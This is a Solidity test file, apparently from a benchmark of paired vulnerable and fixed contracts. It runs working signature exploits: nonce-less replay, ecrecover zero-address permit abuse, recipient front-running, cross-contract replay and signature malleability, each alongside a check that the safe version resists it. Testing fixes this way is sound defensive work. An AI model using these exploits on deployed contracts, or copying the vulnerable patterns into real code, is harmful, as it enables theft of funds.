// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "./Helpers.sol";
import {Cheque as V01} from "../../src/pairs/B5/B5_01_vul.sol";
import {Cheque as S01} from "../../src/pairs/B5/B5_01_safe.sol";
import {PermitToken as V02} from "../../src/pairs/B5/B5_02_vul.sol";
import {PermitToken as S02} from "../../src/pairs/B5/B5_02_safe.sol";
import {Airdrop as V03} from "../../src/pairs/B5/B5_03_vul.sol";
import {Airdrop as S03} from "../../src/pairs/B5/B5_03_safe.sol";
import {Payout as V04} from "../../src/pairs/B5/B5_04_vul.sol";
import {Payout as S04} from "../../src/pairs/B5/B5_04_safe.sol";
import {Voucher as V05} from "../../src/pairs/B5/B5_05_vul.sol";
import {Voucher as S05} from "../../src/pairs/B5/B5_05_safe.sol";

contract B5Test is ACTest {
    address signer; uint256 sk;
    uint256 constant N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
    function setUp() public override { super.setUp(); (signer, sk) = makeAddrAndKey("signer"); vm.deal(signer, 100 ether); }
    function _call(address t, bytes memory d) internal returns (bool ok) { (ok,) = t.call(d); }
    function _sig(bytes32 digest) internal view returns (uint8 v, bytes32 r, bytes32 s) { (v, r, s) = vm.sign(sk, digest); }

    // 01 replay (no nonce): the cheque for 1 ether to the attacker is cashed twice
    function test_B5_01_exploit_vul() public {
        vm.prank(signer); V01 c = new V01{value: 5 ether}();
        (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(address(c), block.chainid, attacker, uint256(1 ether))));
        vm.startPrank(attacker);
        c.cash(payable(attacker), 1 ether, v, r, s);
        assertTrue(_call(address(c), abi.encodeWithSignature("cash(address,uint256,uint8,bytes32,bytes32)", attacker, 1 ether, v, r, s)));
        vm.stopPrank();
        assertEq(attacker.balance, 2 ether);
    }
    function test_B5_01_exploit_safe() public {
        vm.prank(signer); S01 c = new S01{value: 5 ether}();
        (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(address(c), block.chainid, attacker, uint256(1 ether), uint256(1))));
        vm.startPrank(attacker);
        c.cash(payable(attacker), 1 ether, 1, v, r, s);
        assertFalse(_call(address(c), abi.encodeWithSignature("cash(address,uint256,uint256,uint8,bytes32,bytes32)", attacker, 1 ether, 1, v, r, s)));
        vm.stopPrank();
        assertEq(attacker.balance, 1 ether);
    }
    function test_B5_01_legit_vul() public { vm.prank(signer); V01 c = new V01{value: 5 ether}(); (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(address(c), block.chainid, bob, uint256(1 ether)))); c.cash(payable(bob), 1 ether, v, r, s); assertEq(bob.balance, 1 ether); }
    function test_B5_01_legit_safe() public { vm.prank(signer); S01 c = new S01{value: 5 ether}(); (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(address(c), block.chainid, bob, uint256(1 ether), uint256(1)))); c.cash(payable(bob), 1 ether, 1, v, r, s); assertEq(bob.balance, 1 ether); }

    // 02 ecrecover returning address(0) accepted for owner == address(0) (burned balance)
    function _a02(address t) internal returns (bool) {
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("permit(address,address,uint256,uint8,bytes32,bytes32)", address(0), attacker, 500, uint8(0), bytes32(0), bytes32(0)))
            && _call(t, abi.encodeWithSignature("transferFrom(address,address,uint256)", address(0), attacker, 500));
        vm.stopPrank();
        return ok && V02(t).balanceOf(attacker) == 500;
    }
    function _l02(address t) internal {
        (address o, uint256 ok_) = makeAddrAndKey("holder");
        bytes32 digest = keccak256(abi.encode(t, block.chainid, o, bob, uint256(10), uint256(0)));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ok_, digest);
        V02(t).permit(o, bob, 10, v, r, s);
        assertEq(V02(t).allowance(o, bob), 10);
    }
    function test_B5_02_exploit_vul() public { assertTrue(_a02(address(new V02(500)))); }
    function test_B5_02_exploit_safe() public { assertFalse(_a02(address(new S02(500)))); }
    function test_B5_02_legit_vul() public { _l02(address(new V02(500))); }
    function test_B5_02_legit_safe() public { _l02(address(new S02(500))); }

    // 03 recipient not bound: the attacker front-runs bob's claim and redirects it
    function test_B5_03_exploit_vul() public {
        vm.prank(signer); V03 a = new V03{value: 5 ether}();
        (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(address(a), block.chainid, uint256(1 ether), uint256(7))));
        vm.prank(attacker); a.claim(payable(attacker), 1 ether, 7, v, r, s);
        assertEq(attacker.balance, 1 ether);
    }
    function test_B5_03_exploit_safe() public {
        vm.prank(signer); S03 a = new S03{value: 5 ether}();
        (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(address(a), block.chainid, bob, uint256(1 ether), uint256(7))));
        vm.prank(attacker);
        assertFalse(_call(address(a), abi.encodeWithSignature("claim(address,uint256,uint256,uint8,bytes32,bytes32)", attacker, 1 ether, 7, v, r, s)));
    }
    function test_B5_03_legit_vul() public { vm.prank(signer); V03 a = new V03{value: 5 ether}(); (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(address(a), block.chainid, uint256(1 ether), uint256(7)))); vm.prank(bob); a.claim(payable(bob), 1 ether, 7, v, r, s); assertEq(bob.balance, 1 ether); }
    function test_B5_03_legit_safe() public { vm.prank(signer); S03 a = new S03{value: 5 ether}(); (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(address(a), block.chainid, bob, uint256(1 ether), uint256(7)))); vm.prank(bob); a.claim(payable(bob), 1 ether, 7, v, r, s); assertEq(bob.balance, 1 ether); }

    // 04 cross-contract replay: a signature for deployment A is valid on deployment B
    function test_B5_04_exploit_vul() public {
        V04 a = new V04{value: 2 ether}(signer); V04 b = new V04{value: 2 ether}(signer);
        a; // signature intended for contract a
        (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(attacker, uint256(1 ether), uint256(1))));
        vm.startPrank(attacker);
        a.withdraw(payable(attacker), 1 ether, 1, v, r, s);
        assertTrue(_call(address(b), abi.encodeWithSignature("withdraw(address,uint256,uint256,uint8,bytes32,bytes32)", attacker, 1 ether, 1, v, r, s)));
        vm.stopPrank();
        assertEq(attacker.balance, 2 ether);
    }
    function test_B5_04_exploit_safe() public {
        vm.deal(address(this), 10 ether);
        S04 a = new S04{value: 2 ether}(signer); S04 b = new S04{value: 2 ether}(signer);
        (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(address(a), block.chainid, attacker, uint256(1 ether), uint256(1))));
        vm.startPrank(attacker);
        a.withdraw(payable(attacker), 1 ether, 1, v, r, s);
        assertFalse(_call(address(b), abi.encodeWithSignature("withdraw(address,uint256,uint256,uint8,bytes32,bytes32)", attacker, 1 ether, 1, v, r, s)));
        vm.stopPrank();
        assertEq(attacker.balance, 1 ether);
    }
    function test_B5_04_legit_vul() public { V04 a = new V04{value: 2 ether}(signer); (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(bob, uint256(1 ether), uint256(1)))); a.withdraw(payable(bob), 1 ether, 1, v, r, s); assertEq(bob.balance, 1 ether); }
    function test_B5_04_legit_safe() public { S04 a = new S04{value: 2 ether}(signer); (uint8 v, bytes32 r, bytes32 s) = _sig(keccak256(abi.encodePacked(address(a), block.chainid, bob, uint256(1 ether), uint256(1)))); a.withdraw(payable(bob), 1 ether, 1, v, r, s); assertEq(bob.balance, 1 ether); }

    // 05 replay protection keyed on signature bytes: the malleable twin (r, n-s, v') is accepted again
    function _mall(bytes32 digest) internal view returns (bytes memory a, bytes memory b) {
        (uint8 v, bytes32 r, bytes32 s) = _sig(digest);
        a = abi.encode(r, s, v);
        b = abi.encode(r, bytes32(N - uint256(s)), v == 27 ? uint8(28) : uint8(27));
    }
    function test_B5_05_exploit_vul() public {
        vm.prank(signer); V05 c = new V05{value: 5 ether}();
        (bytes memory s1, bytes memory s2) = _mall(keccak256(abi.encodePacked(address(c), block.chainid, attacker, uint256(1 ether))));
        vm.startPrank(attacker);
        c.redeem(payable(attacker), 1 ether, s1);
        assertTrue(_call(address(c), abi.encodeWithSignature("redeem(address,uint256,bytes)", attacker, 1 ether, s2)));
        vm.stopPrank();
        assertEq(attacker.balance, 2 ether);
    }
    function test_B5_05_exploit_safe() public {
        vm.prank(signer); S05 c = new S05{value: 5 ether}();
        (bytes memory s1, bytes memory s2) = _mall(keccak256(abi.encodePacked(address(c), block.chainid, attacker, uint256(1 ether))));
        vm.startPrank(attacker);
        c.redeem(payable(attacker), 1 ether, s1);
        assertFalse(_call(address(c), abi.encodeWithSignature("redeem(address,uint256,bytes)", attacker, 1 ether, s2)));
        vm.stopPrank();
        assertEq(attacker.balance, 1 ether);
    }
    function test_B5_05_legit_vul() public { vm.prank(signer); V05 c = new V05{value: 5 ether}(); (bytes memory s1,) = _mall(keccak256(abi.encodePacked(address(c), block.chainid, bob, uint256(1 ether)))); c.redeem(payable(bob), 1 ether, s1); assertEq(bob.balance, 1 ether); }
    function test_B5_05_legit_safe() public { vm.prank(signer); S05 c = new S05{value: 5 ether}(); (bytes memory s1,) = _mall(keccak256(abi.encodePacked(address(c), block.chainid, bob, uint256(1 ether)))); c.redeem(payable(bob), 1 ether, s1); assertEq(bob.balance, 1 ether); }
    receive() external payable {}
}
